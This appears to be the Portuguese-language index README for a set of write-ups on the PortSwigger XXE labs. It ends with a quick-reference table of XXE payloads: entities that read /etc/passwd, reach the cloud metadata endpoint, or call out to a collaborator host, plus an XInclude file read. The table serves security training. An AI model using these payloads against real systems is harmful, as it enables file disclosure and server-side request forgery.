# XXE — XML External Entity Injection

> Labs do PortSwigger Web Security Academy sobre XXE.

## Índice

| # | Arquivo | Nome do Lab | Nível |
|---|---------|-------------|-------|
| 01 | [lab-01-external-entity-file-read.md](lab-01-external-entity-file-read.md) | Exploiting XXE using external entities to retrieve files | Apprentice |
| 02 | [lab-02-xxe-ssrf-aws-metadata.md](lab-02-xxe-ssrf-aws-metadata.md) | Exploiting XXE to perform SSRF attacks | Apprentice |
| 03 | [lab-03-blind-oob-interaction.md](lab-03-blind-oob-interaction.md) | Blind XXE with out-of-band interaction | Practitioner |
| 04 | [lab-04-blind-oob-parameter-entities.md](lab-04-blind-oob-parameter-entities.md) | Blind XXE with out-of-band interaction via XML parameter entities | Practitioner |
| 05 | [lab-05-blind-exfiltrate-dtd-externo.md](lab-05-blind-exfiltrate-dtd-externo.md) | Exploiting blind XXE to exfiltrate data using a malicious external DTD | Practitioner |
| 06 | [lab-06-blind-via-erro.md](lab-06-blind-via-erro.md) | Exploiting blind XXE to retrieve data via error messages | Practitioner |
| 07 | [lab-07-xinclude-file-read.md](lab-07-xinclude-file-read.md) | Exploiting XInclude to retrieve files | Practitioner |
| 08 | [lab-08-xxe-svg-upload.md](lab-08-xxe-svg-upload.md) | Exploiting XXE via image file upload | Practitioner |
| 09 | [lab-09-xxe-dtd-local-repurposed.md](lab-09-xxe-dtd-local-repurposed.md) | Exploiting XXE to retrieve data by repurposing a local DTD | Expert |

## Referência Rápida de Payloads

| Técnica | Payload base |
|---------|--------------|
| Entidade externa básica | `<!ENTITY xxe SYSTEM "file:///etc/passwd">` |
| SSRF via entidade | `<!ENTITY xxe SYSTEM "http://169.254.169.254/...">` |
| Blind OOB | `<!ENTITY xxe SYSTEM "http://collaborator.com">` |
| Entidade de parâmetro OOB | `<!ENTITY % xxe SYSTEM "http://collaborator.com"> %xxe;` |
| DTD externo + exfiltração | Encadeamento em DTD hospedado externamente |
| DTD externo + erro | Arquivo inexistente com dados no path |
| XInclude | `<xi:include parse="text" href="file:///etc/passwd"/>` |
| SVG upload | SVG com DOCTYPE malicioso |
| DTD local repurposado | Redefinição de entidade em DTD do sistema |
